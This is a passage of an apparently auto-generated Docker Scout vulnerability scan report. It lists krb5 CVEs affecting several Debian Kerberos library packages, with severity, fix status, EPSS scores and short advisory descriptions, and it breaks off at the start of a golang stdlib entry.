In MIT krb5 (aka Kerberos 5) before 1.22.4, the KDC skips the TGS authenticator checksum validation if the request cannot be decoded by the KDC's simple ASN.1 DER decoder. Using this flaw, an attacker who records a TGS request can cause the KDC to issue tickets with parameters of the attacker's choosing for the next few minutes. The attacker will not obtain the issued tickets' session keys, and thus cannot authenticate to application servers using them. An attacker could use this vulnerability to falsify messages in the KDC log. An attacker with privileges under the traditional S4U2Proxy authorization model, but not the ok-to-auth-as-delegate privilege, could use this attack to create false evidence tickets.

---
- krb5 <unfixed> (bug https://bugs.debian.org/cgi-bin/bugreport.cgi?bug=1157658)
https://mailman.mit.edu/pipermail/kerberos-announce/2026q4/000214.html

</blockquote>
</details>

<a href="https://scout.docker.com/v/CVE-2026-131917?s=debian&n=krb5&ns=debian&t=deb&osn=debian&osv=13&vr=%3E0"><img alt="medium : CVE--2026--131917" src="https://img.shields.io/badge/CVE--2026--131917-lightgrey?label=medium%20&labelColor=fbb552"/></a> 

<table>
<tr><td>Affected range</td><td><code>>0</code></td></tr>
<tr><td>Fixed version</td><td><strong>Not Fixed</strong></td></tr>
<tr><td>EPSS Score</td><td><code>0.610%</code></td></tr>
<tr><td>EPSS Percentile</td><td><code>51st percentile</code></td></tr>
</table>

<details><summary>Description</summary>
<blockquote>

MIT krb5 (aka Kerberos 5) before 1.22.4 is vulnerable to a ping-pong denial of service attack against kadmind via the password-change service.

---
- krb5 <unfixed> (bug https://bugs.debian.org/cgi-bin/bugreport.cgi?bug=1157658)
https://mailman.mit.edu/pipermail/kerberos-announce/2026q4/000214.html

</blockquote>
</details>

<a href="https://scout.docker.com/v/CVE-2024-26461?s=debian&n=krb5&ns=debian&t=deb&osn=debian&osv=13&vr=%3E0"><img alt="low : CVE--2024--26461" src="https://img.shields.io/badge/CVE--2024--26461-lightgrey?label=low%20&labelColor=fce1a9"/></a> 

<table>
<tr><td>Affected range</td><td><code>>0</code></td></tr>
<tr><td>Fixed version</td><td><strong>Not Fixed</strong></td></tr>
<tr><td>EPSS Score</td><td><code>1.128%</code></td></tr>
<tr><td>EPSS Percentile</td><td><code>68th percentile</code></td></tr>
</table>

<details><summary>Description</summary>
<blockquote>

Kerberos 5 (aka krb5) 1.21.2 contains a memory leak vulnerability in /krb5/src/lib/gssapi/krb5/k5sealv3.c.

---
- krb5 1.22.1-2 (bug https://bugs.debian.org/cgi-bin/bugreport.cgi?bug=1098754; unimportant)
https://github.com/LuMingYinDetect/krb5_defects/blob/main/krb5_detect_2.md
Fixed by: https://github.com/krb5/krb5/commit/c5f9c816107f70139de11b38aa02db2f1774ee0d (krb5-1.22-beta1)
Codepath cannot be triggered via API calls, negligible security impact
https://mailman.mit.edu/pipermail/kerberos/2024-March/023095.html

</blockquote>
</details>

<a href="https://scout.docker.com/v/CVE-2024-26458?s=debian&n=krb5&ns=debian&t=deb&osn=debian&osv=13&vr=%3E0"><img alt="low : CVE--2024--26458" src="https://img.shields.io/badge/CVE--2024--26458-lightgrey?label=low%20&labelColor=fce1a9"/></a> 

<table>
<tr><td>Affected range</td><td><code>>0</code></td></tr>
<tr><td>Fixed version</td><td><strong>Not Fixed</strong></td></tr>
<tr><td>EPSS Score</td><td><code>0.808%</code></td></tr>
<tr><td>EPSS Percentile</td><td><code>59th percentile</code></td></tr>
</table>

<details><summary>Description</summary>
<blockquote>

Kerberos 5 (aka krb5) 1.21.2 contains a memory leak in /krb5/src/lib/rpc/pmap_rmt.c.

---
- krb5 1.22.1-2 (bug https://bugs.debian.org/cgi-bin/bugreport.cgi?bug=1098754; unimportant)
https://github.com/LuMingYinDetect/krb5_defects/blob/main/krb5_detect_1.md
Fixed by: https://github.com/krb5/krb5/commit/c5f9c816107f70139de11b38aa02db2f1774ee0d (krb5-1.22-beta1)
Unused codepath, negligible security impact
https://mailman.mit.edu/pipermail/kerberos/2024-March/023095.html

</blockquote>
</details>

<a href="https://scout.docker.com/v/CVE-2018-5709?s=debian&n=krb5&ns=debian&t=deb&osn=debian&osv=13&vr=%3E0"><img alt="low : CVE--2018--5709" src="https://img.shields.io/badge/CVE--2018--5709-lightgrey?label=low%20&labelColor=fce1a9"/></a> 

<table>
<tr><td>Affected range</td><td><code>>0</code></td></tr>
<tr><td>Fixed version</td><td><strong>Not Fixed</strong></td></tr>
<tr><td>EPSS Score</td><td><code>2.049%</code></td></tr>
<tr><td>EPSS Percentile</td><td><code>82nd percentile</code></td></tr>
</table>

<details><summary>Description</summary>
<blockquote>

An issue was discovered in MIT Kerberos 5 (aka krb5) through 1.16. There is a variable "dbentry->n_key_data" in kadmin/dbutil/dump.c that can store 16-bit data but unknowingly the developer has assigned a "u4" variable to it, which is for 32-bit data. An attacker can use this vulnerability to affect other artifacts of the database as we know that a Kerberos database dump file contains trusted data.

---
- krb5 <unfixed> (unimportant; bug https://bugs.debian.org/cgi-bin/bugreport.cgi?bug=889684)
https://github.com/poojamnit/Kerberos-V5-1.16-Vulnerabilities/tree/master/Integer%20Overflow
non-issue, codepath is only run on trusted input, potential integer
overflow is non-issue

</blockquote>
</details>
</details></td></tr>

<tr><td valign="top">
<details><summary><img alt="critical: 0" src="https://img.shields.io/badge/C-0-lightgrey"/> <img alt="high: 4" src="https://img.shields.io/badge/H-4-e25d68"/> <img alt="medium: 4" src="https://img.shields.io/badge/M-4-fbb552"/> <img alt="low: 3" src="https://img.shields.io/badge/L-3-fce1a9"/> <!-- unspecified: 0 --><strong>libk5crypto3</strong> <code>1.21.3-5+deb13u2</code> (deb)</summary>

<small><code>pkg:deb/debian/libk5crypto3@1.21.3-5%2Bdeb13u2?arch=amd64&distro=debian-13.8&upstream=krb5</code></small><br/>
<a href="https://scout.docker.com/v/CVE-2026-144714?s=debian&n=krb5&ns=debian&t=deb&osn=debian&osv=13&vr=%3E0"><img alt="high : CVE--2026--144714" src="https://img.shields.io/badge/CVE--2026--144714-lightgrey?label=high%20&labelColor=e25d68"/></a> 

<table>
<tr><td>Affected range</td><td><code>>0</code></td></tr>
<tr><td>Fixed version</td><td><strong>Not Fixed</strong></td></tr>
<tr><td>EPSS Score</td><td><code>0.743%</code></td></tr>
<tr><td>EPSS Percentile</td><td><code>57th percentile</code></td></tr>
</table>

<details><summary>Description</summary>
<blockquote>

In MIT krb5 (aka Kerberos 5) before 1.22.4, an authenticated attacker can exhaust the memory resources of a KDC via a single request, due to quadratic memory consumption in the process of looking for an alternate cross-realm TGS principal.

---
- krb5 <unfixed> (bug https://bugs.debian.org/cgi-bin/bugreport.cgi?bug=1157658)
https://mailman.mit.edu/pipermail/kerberos-announce/2026q4/000214.html

</blockquote>
</details>

<a href="https://scout.docker.com/v/CVE-2026-137717?s=debian&n=krb5&ns=debian&t=deb&osn=debian&osv=13&vr=%3E0"><img alt="high : CVE--2026--137717" src="https://img.shields.io/badge/CVE--2026--137717-lightgrey?label=high%20&labelColor=e25d68"/></a> 

<table>
<tr><td>Affected range</td><td><code>>0</code></td></tr>
<tr><td>Fixed version</td><td><strong>Not Fixed</strong></td></tr>
<tr><td>EPSS Score</td><td><code>0.776%</code></td></tr>
<tr><td>EPSS Percentile</td><td><code>58th percentile</code></td></tr>
</table>

<details><summary>Description</summary>
<blockquote>

In MIT krb5 (aka Kerberos 5) 1.10 through 1.22.x before 1.22.4, an unauthenticated attacker can crash the KDC by exhausting its stack, by using many padata elements in an AS-REQ.

---
- krb5 1.22.1-2

</blockquote>
</details>

<a href="https://scout.docker.com/v/CVE-2026-144713?s=debian&n=krb5&ns=debian&t=deb&osn=debian&osv=13&vr=%3E0"><img alt="high : CVE--2026--144713" src="https://img.shields.io/badge/CVE--2026--144713-lightgrey?label=high%20&labelColor=e25d68"/></a> 

<table>
<tr><td>Affected range</td><td><code>>0</code></td></tr>
<tr><td>Fixed version</td><td><strong>Not Fixed</strong></td></tr>
<tr><td>EPSS Score</td><td><code>0.415%</code></td></tr>
<tr><td>EPSS Percentile</td><td><code>37th percentile</code></td></tr>
</table>

<details><summary>Description</summary>
<blockquote>

In MIT krb5 (aka Kerberos 5) 1.8 through 1.22.x before 1.22.4, an attacker with control of a Kerberos realm connected to the local realm can issue tickets whose clients improperly match rule-based auth_to_local configuration directives intended to match principals in other realms.

---
- krb5 <unfixed> (bug https://bugs.debian.org/cgi-bin/bugreport.cgi?bug=1157658)
https://mailman.mit.edu/pipermail/kerberos-announce/2026q4/000214.html

</blockquote>
</details>

<a href="https://scout.docker.com/v/CVE-2026-144715?s=debian&n=krb5&ns=debian&t=deb&osn=debian&osv=13&vr=%3E0"><img alt="high : CVE--2026--144715" src="https://img.shields.io/badge/CVE--2026--144715-lightgrey?label=high%20&labelColor=e25d68"/></a> 

<table>
<tr><td>Affected range</td><td><code>>0</code></td></tr>
<tr><td>Fixed version</td><td><strong>Not Fixed</strong></td></tr>
<tr><td>EPSS Score</td><td><code>0.579%</code></td></tr>
<tr><td>EPSS Percentile</td><td><code>49th percentile</code></td></tr>
</table>

<details><summary>Description</summary>
<blockquote>

In KDB in MIT krb5 (aka Kerberos 5) before 1.22.4, an attacker can possibly cause KDC or kadmind memory corruption when a database entry contains an oversized long-term key (which might exist if the set-key privilege were used to created it).

---
- krb5 <unfixed>
https://bugzilla.redhat.com/show_bug.cgi?id=2601850

</blockquote>
</details>

<a href="https://scout.docker.com/v/CVE-2026-144716?s=debian&n=krb5&ns=debian&t=deb&osn=debian&osv=13&vr=%3E0"><img alt="medium : CVE--2026--144716" src="https://img.shields.io/badge/CVE--2026--144716-lightgrey?label=medium%20&labelColor=fbb552"/></a> 

<table>
<tr><td>Affected range</td><td><code>>0</code></td></tr>
<tr><td>Fixed version</td><td><strong>Not Fixed</strong></td></tr>
<tr><td>EPSS Score</td><td><code>0.476%</code></td></tr>
<tr><td>EPSS Percentile</td><td><code>42nd percentile</code></td></tr>
</table>

<details><summary>Description</summary>
<blockquote>

In MIT krb5 (aka Kerberos 5) 1.7 through 1.22.x before 1.22.4, an attacker in possession of a two-component principal whose first component is a left substring of "kiprop" can authenticate to kadmind's iprop service as any client principal and obtain access to Kerberos database contents, including key data encrypted in the database master key.

---
- krb5 <unfixed> (bug https://bugs.debian.org/cgi-bin/bugreport.cgi?bug=1157658)
https://mailman.mit.edu/pipermail/kerberos-announce/2026q4/000214.html

</blockquote>
</details>

<a href="https://scout.docker.com/v/CVE-2026-138338?s=debian&n=krb5&ns=debian&t=deb&osn=debian&osv=13&vr=%3E0"><img alt="medium : CVE--2026--138338" src="https://img.shields.io/badge/CVE--2026--138338-lightgrey?label=medium%20&labelColor=fbb552"/></a> 

<table>
<tr><td>Affected range</td><td><code>>0</code></td></tr>
<tr><td>Fixed version</td><td><strong>Not Fixed</strong></td></tr>
<tr><td>EPSS Score</td><td><code>0.464%</code></td></tr>
<tr><td>EPSS Percentile</td><td><code>41st percentile</code></td></tr>
</table>

<details><summary>Description</summary>
<blockquote>

In MIT krb5 (aka Kerberos 5) 1.8 through 1.22.x before 1.22.4, an attacker can circumvent the account lockout system by sending multiple pa-data elements in an AS-REQ.

---
- krb5 <unfixed> (bug https://bugs.debian.org/cgi-bin/bugreport.cgi?bug=1157658)
https://mailman.mit.edu/pipermail/kerberos-announce/2026q4/000214.html

</blockquote>
</details>

<a href="https://scout.docker.com/v/CVE-2026-131918?s=debian&n=krb5&ns=debian&t=deb&osn=debian&osv=13&vr=%3E0"><img alt="medium : CVE--2026--131918" src="https://img.shields.io/badge/CVE--2026--131918-lightgrey?label=medium%20&labelColor=fbb552"/></a> 

<table>
<tr><td>Affected range</td><td><code>>0</code></td></tr>
<tr><td>Fixed version</td><td><strong>Not Fixed</strong></td></tr>
<tr><td>EPSS Score</td><td><code>0.338%</code></td></tr>
<tr><td>EPSS Percentile</td><td><code>28th percentile</code></td></tr>
</table>

<details><summary>Description</summary>
<blockquote>

In MIT krb5 (aka Kerberos 5) before 1.22.4, the KDC skips the TGS authenticator checksum validation if the request cannot be decoded by the KDC's simple ASN.1 DER decoder. Using this flaw, an attacker who records a TGS request can cause the KDC to issue tickets with parameters of the attacker's choosing for the next few minutes. The attacker will not obtain the issued tickets' session keys, and thus cannot authenticate to application servers using them. An attacker could use this vulnerability to falsify messages in the KDC log. An attacker with privileges under the traditional S4U2Proxy authorization model, but not the ok-to-auth-as-delegate privilege, could use this attack to create false evidence tickets.

---
- krb5 <unfixed> (bug https://bugs.debian.org/cgi-bin/bugreport.cgi?bug=1157658)
https://mailman.mit.edu/pipermail/kerberos-announce/2026q4/000214.html

</blockquote>
</details>

<a href="https://scout.docker.com/v/CVE-2026-131917?s=debian&n=krb5&ns=debian&t=deb&osn=debian&osv=13&vr=%3E0"><img alt="medium : CVE--2026--131917" src="https://img.shields.io/badge/CVE--2026--131917-lightgrey?label=medium%20&labelColor=fbb552"/></a> 

<table>
<tr><td>Affected range</td><td><code>>0</code></td></tr>
<tr><td>Fixed version</td><td><strong>Not Fixed</strong></td></tr>
<tr><td>EPSS Score</td><td><code>0.610%</code></td></tr>
<tr><td>EPSS Percentile</td><td><code>51st percentile</code></td></tr>
</table>

<details><summary>Description</summary>
<blockquote>

MIT krb5 (aka Kerberos 5) before 1.22.4 is vulnerable to a ping-pong denial of service attack against kadmind via the password-change service.

---
- krb5 <unfixed> (bug https://bugs.debian.org/cgi-bin/bugreport.cgi?bug=1157658)
https://mailman.mit.edu/pipermail/kerberos-announce/2026q4/000214.html

</blockquote>
</details>

<a href="https://scout.docker.com/v/CVE-2024-26461?s=debian&n=krb5&ns=debian&t=deb&osn=debian&osv=13&vr=%3E0"><img alt="low : CVE--2024--26461" src="https://img.shields.io/badge/CVE--2024--26461-lightgrey?label=low%20&labelColor=fce1a9"/></a> 

<table>
<tr><td>Affected range</td><td><code>>0</code></td></tr>
<tr><td>Fixed version</td><td><strong>Not Fixed</strong></td></tr>
<tr><td>EPSS Score</td><td><code>1.128%</code></td></tr>
<tr><td>EPSS Percentile</td><td><code>68th percentile</code></td></tr>
</table>

<details><summary>Description</summary>
<blockquote>

Kerberos 5 (aka krb5) 1.21.2 contains a memory leak vulnerability in /krb5/src/lib/gssapi/krb5/k5sealv3.c.

---
- krb5 1.22.1-2 (bug https://bugs.debian.org/cgi-bin/bugreport.cgi?bug=1098754; unimportant)
https://github.com/LuMingYinDetect/krb5_defects/blob/main/krb5_detect_2.md
Fixed by: https://github.com/krb5/krb5/commit/c5f9c816107f70139de11b38aa02db2f1774ee0d (krb5-1.22-beta1)
Codepath cannot be triggered via API calls, negligible security impact
https://mailman.mit.edu/pipermail/kerberos/2024-March/023095.html

</blockquote>
</details>

<a href="https://scout.docker.com/v/CVE-2024-26458?s=debian&n=krb5&ns=debian&t=deb&osn=debian&osv=13&vr=%3E0"><img alt="low : CVE--2024--26458" src="https://img.shields.io/badge/CVE--2024--26458-lightgrey?label=low%20&labelColor=fce1a9"/></a> 

<table>
<tr><td>Affected range</td><td><code>>0</code></td></tr>
<tr><td>Fixed version</td><td><strong>Not Fixed</strong></td></tr>
<tr><td>EPSS Score</td><td><code>0.808%</code></td></tr>
<tr><td>EPSS Percentile</td><td><code>59th percentile</code></td></tr>
</table>

<details><summary>Description</summary>
<blockquote>

Kerberos 5 (aka krb5) 1.21.2 contains a memory leak in /krb5/src/lib/rpc/pmap_rmt.c.

---
- krb5 1.22.1-2 (bug https://bugs.debian.org/cgi-bin/bugreport.cgi?bug=1098754; unimportant)
https://github.com/LuMingYinDetect/krb5_defects/blob/main/krb5_detect_1.md
Fixed by: https://github.com/krb5/krb5/commit/c5f9c816107f70139de11b38aa02db2f1774ee0d (krb5-1.22-beta1)
Unused codepath, negligible security impact
https://mailman.mit.edu/pipermail/kerberos/2024-March/023095.html

</blockquote>
</details>

<a href="https://scout.docker.com/v/CVE-2018-5709?s=debian&n=krb5&ns=debian&t=deb&osn=debian&osv=13&vr=%3E0"><img alt="low : CVE--2018--5709" src="https://img.shields.io/badge/CVE--2018--5709-lightgrey?label=low%20&labelColor=fce1a9"/></a> 

<table>
<tr><td>Affected range</td><td><code>>0</code></td></tr>
<tr><td>Fixed version</td><td><strong>Not Fixed</strong></td></tr>
<tr><td>EPSS Score</td><td><code>2.049%</code></td></tr>
<tr><td>EPSS Percentile</td><td><code>82nd percentile</code></td></tr>
</table>

<details><summary>Description</summary>
<blockquote>

An issue was discovered in MIT Kerberos 5 (aka krb5) through 1.16. There is a variable "dbentry->n_key_data" in kadmin/dbutil/dump.c that can store 16-bit data but unknowingly the developer has assigned a "u4" variable to it, which is for 32-bit data. An attacker can use this vulnerability to affect other artifacts of the database as we know that a Kerberos database dump file contains trusted data.

---
- krb5 <unfixed> (unimportant; bug https://bugs.debian.org/cgi-bin/bugreport.cgi?bug=889684)
https://github.com/poojamnit/Kerberos-V5-1.16-Vulnerabilities/tree/master/Integer%20Overflow
non-issue, codepath is only run on trusted input, potential integer
overflow is non-issue

</blockquote>
</details>
</details></td></tr>

<tr><td valign="top">
<details><summary><img alt="critical: 0" src="https://img.shields.io/badge/C-0-lightgrey"/> <img alt="high: 4" src="https://img.shields.io/badge/H-4-e25d68"/> <img alt="medium: 4" src="https://img.shields.io/badge/M-4-fbb552"/> <img alt="low: 3" src="https://img.shields.io/badge/L-3-fce1a9"/> <!-- unspecified: 0 --><strong>libgssapi-krb5-2</strong> <code>1.21.3-5+deb13u2</code> (deb)</summary>

<small><code>pkg:deb/debian/libgssapi-krb5-2@1.21.3-5%2Bdeb13u2?arch=amd64&distro=debian-13.8&upstream=krb5</code></small><br/>
<a href="https://scout.docker.com/v/CVE-2026-144714?s=debian&n=krb5&ns=debian&t=deb&osn=debian&osv=13&vr=%3E0"><img alt="high : CVE--2026--144714" src="https://img.shields.io/badge/CVE--2026--144714-lightgrey?label=high%20&labelColor=e25d68"/></a> 

<table>
<tr><td>Affected range</td><td><code>>0</code></td></tr>
<tr><td>Fixed version</td><td><strong>Not Fixed</strong></td></tr>
<tr><td>EPSS Score</td><td><code>0.743%</code></td></tr>
<tr><td>EPSS Percentile</td><td><code>57th percentile</code></td></tr>
</table>

<details><summary>Description</summary>
<blockquote>

In MIT krb5 (aka Kerberos 5) before 1.22.4, an authenticated attacker can exhaust the memory resources of a KDC via a single request, due to quadratic memory consumption in the process of looking for an alternate cross-realm TGS principal.

---
- krb5 <unfixed> (bug https://bugs.debian.org/cgi-bin/bugreport.cgi?bug=1157658)
https://mailman.mit.edu/pipermail/kerberos-announce/2026q4/000214.html

</blockquote>
</details>

<a href="https://scout.docker.com/v/CVE-2026-137717?s=debian&n=krb5&ns=debian&t=deb&osn=debian&osv=13&vr=%3E0"><img alt="high : CVE--2026--137717" src="https://img.shields.io/badge/CVE--2026--137717-lightgrey?label=high%20&labelColor=e25d68"/></a> 

<table>
<tr><td>Affected range</td><td><code>>0</code></td></tr>
<tr><td>Fixed version</td><td><strong>Not Fixed</strong></td></tr>
<tr><td>EPSS Score</td><td><code>0.776%</code></td></tr>
<tr><td>EPSS Percentile</td><td><code>58th percentile</code></td></tr>
</table>

<details><summary>Description</summary>
<blockquote>

In MIT krb5 (aka Kerberos 5) 1.10 through 1.22.x before 1.22.4, an unauthenticated attacker can crash the KDC by exhausting its stack, by using many padata elements in an AS-REQ.

---
- krb5 1.22.1-2

</blockquote>
</details>

<a href="https://scout.docker.com/v/CVE-2026-144713?s=debian&n=krb5&ns=debian&t=deb&osn=debian&osv=13&vr=%3E0"><img alt="high : CVE--2026--144713" src="https://img.shields.io/badge/CVE--2026--144713-lightgrey?label=high%20&labelColor=e25d68"/></a> 

<table>
<tr><td>Affected range</td><td><code>>0</code></td></tr>
<tr><td>Fixed version</td><td><strong>Not Fixed</strong></td></tr>
<tr><td>EPSS Score</td><td><code>0.415%</code></td></tr>
<tr><td>EPSS Percentile</td><td><code>37th percentile</code></td></tr>
</table>

<details><summary>Description</summary>
<blockquote>

In MIT krb5 (aka Kerberos 5) 1.8 through 1.22.x before 1.22.4, an attacker with control of a Kerberos realm connected to the local realm can issue tickets whose clients improperly match rule-based auth_to_local configuration directives intended to match principals in other realms.

---
- krb5 <unfixed> (bug https://bugs.debian.org/cgi-bin/bugreport.cgi?bug=1157658)
https://mailman.mit.edu/pipermail/kerberos-announce/2026q4/000214.html

</blockquote>
</details>

<a href="https://scout.docker.com/v/CVE-2026-144715?s=debian&n=krb5&ns=debian&t=deb&osn=debian&osv=13&vr=%3E0"><img alt="high : CVE--2026--144715" src="https://img.shields.io/badge/CVE--2026--144715-lightgrey?label=high%20&labelColor=e25d68"/></a> 

<table>
<tr><td>Affected range</td><td><code>>0</code></td></tr>
<tr><td>Fixed version</td><td><strong>Not Fixed</strong></td></tr>
<tr><td>EPSS Score</td><td><code>0.579%</code></td></tr>
<tr><td>EPSS Percentile</td><td><code>49th percentile</code></td></tr>
</table>

<details><summary>Description</summary>
<blockquote>

In KDB in MIT krb5 (aka Kerberos 5) before 1.22.4, an attacker can possibly cause KDC or kadmind memory corruption when a database entry contains an oversized long-term key (which might exist if the set-key privilege were used to created it).

---
- krb5 <unfixed>
https://bugzilla.redhat.com/show_bug.cgi?id=2601850

</blockquote>
</details>

<a href="https://scout.docker.com/v/CVE-2026-144716?s=debian&n=krb5&ns=debian&t=deb&osn=debian&osv=13&vr=%3E0"><img alt="medium : CVE--2026--144716" src="https://img.shields.io/badge/CVE--2026--144716-lightgrey?label=medium%20&labelColor=fbb552"/></a> 

<table>
<tr><td>Affected range</td><td><code>>0</code></td></tr>
<tr><td>Fixed version</td><td><strong>Not Fixed</strong></td></tr>
<tr><td>EPSS Score</td><td><code>0.476%</code></td></tr>
<tr><td>EPSS Percentile</td><td><code>42nd percentile</code></td></tr>
</table>

<details><summary>Description</summary>
<blockquote>

In MIT krb5 (aka Kerberos 5) 1.7 through 1.22.x before 1.22.4, an attacker in possession of a two-component principal whose first component is a left substring of "kiprop" can authenticate to kadmind's iprop service as any client principal and obtain access to Kerberos database contents, including key data encrypted in the database master key.

---
- krb5 <unfixed> (bug https://bugs.debian.org/cgi-bin/bugreport.cgi?bug=1157658)
https://mailman.mit.edu/pipermail/kerberos-announce/2026q4/000214.html

</blockquote>
</details>

<a href="https://scout.docker.com/v/CVE-2026-138338?s=debian&n=krb5&ns=debian&t=deb&osn=debian&osv=13&vr=%3E0"><img alt="medium : CVE--2026--138338" src="https://img.shields.io/badge/CVE--2026--138338-lightgrey?label=medium%20&labelColor=fbb552"/></a> 

<table>
<tr><td>Affected range</td><td><code>>0</code></td></tr>
<tr><td>Fixed version</td><td><strong>Not Fixed</strong></td></tr>
<tr><td>EPSS Score</td><td><code>0.464%</code></td></tr>
<tr><td>EPSS Percentile</td><td><code>41st percentile</code></td></tr>
</table>

<details><summary>Description</summary>
<blockquote>

In MIT krb5 (aka Kerberos 5) 1.8 through 1.22.x before 1.22.4, an attacker can circumvent the account lockout system by sending multiple pa-data elements in an AS-REQ.

---
- krb5 <unfixed> (bug https://bugs.debian.org/cgi-bin/bugreport.cgi?bug=1157658)
https://mailman.mit.edu/pipermail/kerberos-announce/2026q4/000214.html

</blockquote>
</details>

<a href="https://scout.docker.com/v/CVE-2026-131918?s=debian&n=krb5&ns=debian&t=deb&osn=debian&osv=13&vr=%3E0"><img alt="medium : CVE--2026--131918" src="https://img.shields.io/badge/CVE--2026--131918-lightgrey?label=medium%20&labelColor=fbb552"/></a> 

<table>
<tr><td>Affected range</td><td><code>>0</code></td></tr>
<tr><td>Fixed version</td><td><strong>Not Fixed</strong></td></tr>
<tr><td>EPSS Score</td><td><code>0.338%</code></td></tr>
<tr><td>EPSS Percentile</td><td><code>28th percentile</code></td></tr>
</table>

<details><summary>Description</summary>
<blockquote>

In MIT krb5 (aka Kerberos 5) before 1.22.4, the KDC skips the TGS authenticator checksum validation if the request cannot be decoded by the KDC's simple ASN.1 DER decoder. Using this flaw, an attacker who records a TGS request can cause the KDC to issue tickets with parameters of the attacker's choosing for the next few minutes. The attacker will not obtain the issued tickets' session keys, and thus cannot authenticate to application servers using them. An attacker could use this vulnerability to falsify messages in the KDC log. An attacker with privileges under the traditional S4U2Proxy authorization model, but not the ok-to-auth-as-delegate privilege, could use this attack to create false evidence tickets.

---
- krb5 <unfixed> (bug https://bugs.debian.org/cgi-bin/bugreport.cgi?bug=1157658)
https://mailman.mit.edu/pipermail/kerberos-announce/2026q4/000214.html

</blockquote>
</details>

<a href="https://scout.docker.com/v/CVE-2026-131917?s=debian&n=krb5&ns=debian&t=deb&osn=debian&osv=13&vr=%3E0"><img alt="medium : CVE--2026--131917" src="https://img.shields.io/badge/CVE--2026--131917-lightgrey?label=medium%20&labelColor=fbb552"/></a> 

<table>
<tr><td>Affected range</td><td><code>>0</code></td></tr>
<tr><td>Fixed version</td><td><strong>Not Fixed</strong></td></tr>
<tr><td>EPSS Score</td><td><code>0.610%</code></td></tr>
<tr><td>EPSS Percentile</td><td><code>51st percentile</code></td></tr>
</table>

<details><summary>Description</summary>
<blockquote>

MIT krb5 (aka Kerberos 5) before 1.22.4 is vulnerable to a ping-pong denial of service attack against kadmind via the password-change service.

---
- krb5 <unfixed> (bug https://bugs.debian.org/cgi-bin/bugreport.cgi?bug=1157658)
https://mailman.mit.edu/pipermail/kerberos-announce/2026q4/000214.html

</blockquote>
</details>

<a href="https://scout.docker.com/v/CVE-2024-26461?s=debian&n=krb5&ns=debian&t=deb&osn=debian&osv=13&vr=%3E0"><img alt="low : CVE--2024--26461" src="https://img.shields.io/badge/CVE--2024--26461-lightgrey?label=low%20&labelColor=fce1a9"/></a> 

<table>
<tr><td>Affected range</td><td><code>>0</code></td></tr>
<tr><td>Fixed version</td><td><strong>Not Fixed</strong></td></tr>
<tr><td>EPSS Score</td><td><code>1.128%</code></td></tr>
<tr><td>EPSS Percentile</td><td><code>68th percentile</code></td></tr>
</table>

<details><summary>Description</summary>
<blockquote>

Kerberos 5 (aka krb5) 1.21.2 contains a memory leak vulnerability in /krb5/src/lib/gssapi/krb5/k5sealv3.c.

---
- krb5 1.22.1-2 (bug https://bugs.debian.org/cgi-bin/bugreport.cgi?bug=1098754; unimportant)
https://github.com/LuMingYinDetect/krb5_defects/blob/main/krb5_detect_2.md
Fixed by: https://github.com/krb5/krb5/commit/c5f9c816107f70139de11b38aa02db2f1774ee0d (krb5-1.22-beta1)
Codepath cannot be triggered via API calls, negligible security impact
https://mailman.mit.edu/pipermail/kerberos/2024-March/023095.html

</blockquote>
</details>

<a href="https://scout.docker.com/v/CVE-2024-26458?s=debian&n=krb5&ns=debian&t=deb&osn=debian&osv=13&vr=%3E0"><img alt="low : CVE--2024--26458" src="https://img.shields.io/badge/CVE--2024--26458-lightgrey?label=low%20&labelColor=fce1a9"/></a> 

<table>
<tr><td>Affected range</td><td><code>>0</code></td></tr>
<tr><td>Fixed version</td><td><strong>Not Fixed</strong></td></tr>
<tr><td>EPSS Score</td><td><code>0.808%</code></td></tr>
<tr><td>EPSS Percentile</td><td><code>59th percentile</code></td></tr>
</table>

<details><summary>Description</summary>
<blockquote>

Kerberos 5 (aka krb5) 1.21.2 contains a memory leak in /krb5/src/lib/rpc/pmap_rmt.c.

---
- krb5 1.22.1-2 (bug https://bugs.debian.org/cgi-bin/bugreport.cgi?bug=1098754; unimportant)
https://github.com/LuMingYinDetect/krb5_defects/blob/main/krb5_detect_1.md
Fixed by: https://github.com/krb5/krb5/commit/c5f9c816107f70139de11b38aa02db2f1774ee0d (krb5-1.22-beta1)
Unused codepath, negligible security impact
https://mailman.mit.edu/pipermail/kerberos/2024-March/023095.html

</blockquote>
</details>

<a href="https://scout.docker.com/v/CVE-2018-5709?s=debian&n=krb5&ns=debian&t=deb&osn=debian&osv=13&vr=%3E0"><img alt="low : CVE--2018--5709" src="https://img.shields.io/badge/CVE--2018--5709-lightgrey?label=low%20&labelColor=fce1a9"/></a> 

<table>
<tr><td>Affected range</td><td><code>>0</code></td></tr>
<tr><td>Fixed version</td><td><strong>Not Fixed</strong></td></tr>
<tr><td>EPSS Score</td><td><code>2.049%</code></td></tr>
<tr><td>EPSS Percentile</td><td><code>82nd percentile</code></td></tr>
</table>

<details><summary>Description</summary>
<blockquote>

An issue was discovered in MIT Kerberos 5 (aka krb5) through 1.16. There is a variable "dbentry->n_key_data" in kadmin/dbutil/dump.c that can store 16-bit data but unknowingly the developer has assigned a "u4" variable to it, which is for 32-bit data. An attacker can use this vulnerability to affect other artifacts of the database as we know that a Kerberos database dump file contains trusted data.

---
- krb5 <unfixed> (unimportant; bug https://bugs.debian.org/cgi-bin/bugreport.cgi?bug=889684)
https://github.com/poojamnit/Kerberos-V5-1.16-Vulnerabilities/tree/master/Integer%20Overflow
non-issue, codepath is only run on trusted input, potential integer
overflow is non-issue

</blockquote>
</details>
</details></td></tr>

<tr><td valign="top">
<details><summary><img alt="critical: 0" src="https://img.shields.io/badge/C-0-lightgrey"/> <img alt="high: 4" src="https://img.shields.io/badge/H-4-e25d68"/> <img alt="medium: 2" src="https://img.shields.io/badge/M-2-fbb552"/> <img alt="low: 1" src="https://img.shields.io/badge/L-1-fce1a9"/> <!-- unspecified: 0 --><strong>stdlib</strong> <code>1.27.3</code> (golang)</summary>

<small><code>pkg:golang/stdlib@1.27.3</code></small><br/>
<a href="https://scout.docker.com/v/CVE-2026-97050?s=golang&n=stdlib&t=golang&vr=%3E%3D1.27.0-0%2C%3C1.27.5"><img alt="high : CVE--2026--97050" src="https://img.shields.io/badge/CVE--2026--97050-lightgrey?label=high%20&labelColor=e25d68"/></a> 

<table>
<tr><td>Affected range</td><td><code>>=1.27.0-0<br/><1.27.5</code></td></tr>
<tr><td>Fixed version</td><td><code>1.27.5</code></td></tr>
<tr><td>EPSS Score</td><td><code>1.142%</code></td></tr>
<tr><td>EPSS Percentile</td><td><code>69th percentile</code></td></tr>
</table>

<details><summary>Description</summary>
<blockquote>

